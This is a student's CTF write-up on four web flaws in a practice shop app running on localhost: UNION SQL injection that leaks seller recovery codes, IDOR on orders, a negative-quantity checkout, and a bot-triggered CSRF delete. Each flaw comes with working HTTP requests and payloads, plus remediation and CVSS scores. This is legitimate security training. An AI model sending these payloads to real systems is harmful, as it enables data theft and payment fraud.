# ScalerKart CTF Writeups

Student ID: 23BCS10099

I solved these 4 challenges in ScalerKart CTF:

1. UNION SQL Injection - Product Search
2. BOLA - View Any Order
3. Business Logic - Negative-Quantity Cart
4. CSRF - Remove Saved Address

Final status screenshot:

![Solved status](00-status.png)

---

## 1. UNION SQL Injection - Product Search

### Vulnerability Title

UNION SQL Injection in product search

### Description

In this challenge the search box was taking the `q` value and using it in SQL query without proper parameterized query. Because of this I was able to break the query and add a `UNION SELECT` query.

The vulnerable endpoint was:

`GET /products/search?q=...`

When I used the payload, the page showed seller data inside the product search result. So the search page was not only showing products, it was also possible to pull data from other table.

### Steps to Reproduce

1. Login using `customer1 / Customer1234!`.
2. Go to product search and search normal word like `mouse`.
3. Capture that request in Burp Suite.
4. Send it to Repeater.
5. Replace the search value with this:

```sql
' UNION SELECT id, recovery_code, 0, username FROM sellers--
```

Full request:

```http
GET /products/search?q=%27%20UNION%20SELECT%20id%2C%20recovery_code%2C%200%2C%20username%20FROM%20sellers-- HTTP/1.1
Host: localhost:3000
Cookie: session=<customer1_session_cookie>
```

6. After sending it, seller usernames and recovery codes were shown in response.

### Proof of Concept Screenshots

Normal search:

![Normal product search](01-sqli-normal-search.png)

Payload in Burp:

![SQLi Burp payload](01-sqli-burp-payload.png)

Result with seller data:

![SQLi result](01-sqli-result.png)

### Impact

A normal customer account can read sensitive data from database. In my case I got seller recovery codes. In real application this can leak user details, reset codes, order details etc.

### Remediation

Use parameterized SQL query. Do not directly join user input in SQL query.

Example:

```sql
SELECT id, name, price, description
FROM products
WHERE name LIKE ? OR description LIKE ?
```

Also database user should not have access to unnecessary sensitive tables.

### CVSS Score

CVSS v3.1: 6.5 Medium

Vector used in FIRST calculator:

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N
```

---

## 2. BOLA - View Any Order

### Vulnerability Title

BOLA / IDOR in order API

### Description

In this bug, order API was checking login but it was not checking if the order belongs to same logged in user. I changed order id in URL and got another customer's order.

The vulnerable endpoint was:

`GET /api/orders/<order_id>`

### Steps to Reproduce

1. Login as `customer1`.
2. Open orders and capture this request:

```http
GET /api/orders/1 HTTP/1.1
Host: localhost:3000
Cookie: session=<customer1_session_cookie>
```

3. Send request to Burp Repeater.
4. Change order id from `1` to `2`:

```http
GET /api/orders/2 HTTP/1.1
Host: localhost:3000
Cookie: session=<customer1_session_cookie>
```

5. Send request.
6. It returned order details of order `2`, which was not my order.

Response data:

```json
{
  "order_id": 2,
  "card_last4": "1881",
  "shipping_address": "221B Baker Street, Bengaluru",
  "total": 999.0
}
```

### Proof of Concept Screenshots

My order request:

![Original order response](10-bola-result.png)

Changed id to `2`:

![BOLA result](10-bola-request.png)

### Impact

Any logged in customer can change order id and view other users order details. It exposes shipping address, items, total amount and card last 4 digits.

### Remediation

Backend should check object ownership. Before returning any order, check:

```text
order.user_id == session.user_id
```

If it does not match then return `403 Forbidden`.

### CVSS Score

CVSS v3.1: 6.5 Medium

Vector used in FIRST calculator:

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N
```

---

## 3. Business Logic - Negative-Quantity Cart

### Vulnerability Title

Negative quantity accepted in cart

### Description

Here cart update API was accepting negative quantity. Checkout was calculating total using that quantity only. So if I add a product with negative quantity, the total becomes negative.

Vulnerable endpoints:

`POST /cart/update`

`POST /cart/checkout`

### Steps to Reproduce

1. Login as `customer1`.
2. Add one normal item:

```http
POST /cart/update HTTP/1.1
Host: localhost:3000
Cookie: session=<customer1_session_cookie>
Content-Type: application/json

{"product_id":1,"quantity":1}
```

3. Add another item with negative quantity:

```http
POST /cart/update HTTP/1.1
Host: localhost:3000
Cookie: session=<customer1_session_cookie>
Content-Type: application/json

{"product_id":2,"quantity":-100}
```

4. Then checkout:

```http
POST /cart/checkout HTTP/1.1
Host: localhost:3000
Cookie: session=<customer1_session_cookie>
Content-Type: application/json

{}
```

5. Application accepted it and gave negative total.

Response:

```json
{"order_id":3,"total":-449101.0}
```

### Proof of Concept Screenshots

Checkout response:

![Negative cart update](11-negative-cart-update.png)

Cart page:

![Negative cart result](11-negative-cart-result.png)

### Impact

This can affect payment and order amount directly. In real shopping site this can cause financial loss, wrong accounting and refund related issues.

### Remediation

Server should validate quantity. It should allow only positive integer quantity, like `1` to max allowed limit. Negative and zero should be rejected. Checkout should also re-check final amount before order creation.

### CVSS Score

CVSS v3.1: 6.5 Medium

Vector used in FIRST calculator:

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N
```

---

## 4. CSRF - Remove Saved Address

### Vulnerability Title

CSRF in remove saved address

### Description

The remove address action was happening using `GET` request. It did not ask for CSRF token. So if victim browser opens that URL while logged in, address gets removed.

Vulnerable endpoint:

`GET /account/address/remove/<address_id>`

### Steps to Reproduce

1. Login as `customer1`.
2. Open address page:

```text
http://localhost:3000/account/addresses
```

3. Submit this URL in support bug report so bot will visit it:

```http
POST /support/report-bug HTTP/1.1
Host: localhost:3000
Cookie: session=<customer1_session_cookie>
Content-Type: application/json

{"url":"http://localhost:3000/account/address/remove/1"}
```

4. Bot visited the link.
5. Address got removed because only GET request was enough.

### Proof of Concept Screenshots

Address page after removal:

![Addresses page](08-csrf-addresses.png)

Bug report request:

![CSRF request](08-csrf-request.png)

Bug report accepted:

![CSRF result](08-csrf-result.png)

### Impact

Attacker can make logged in user perform action without permission. In this case saved address is deleted. Same issue can be more serious if used for profile, payment method or order changes.

### Remediation

Do not use `GET` for delete action. Use `POST` or `DELETE` and add CSRF token validation. SameSite cookie should also be enabled.

### CVSS Score

CVSS v3.1: 4.3 Medium

Vector used in FIRST calculator:

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N
```
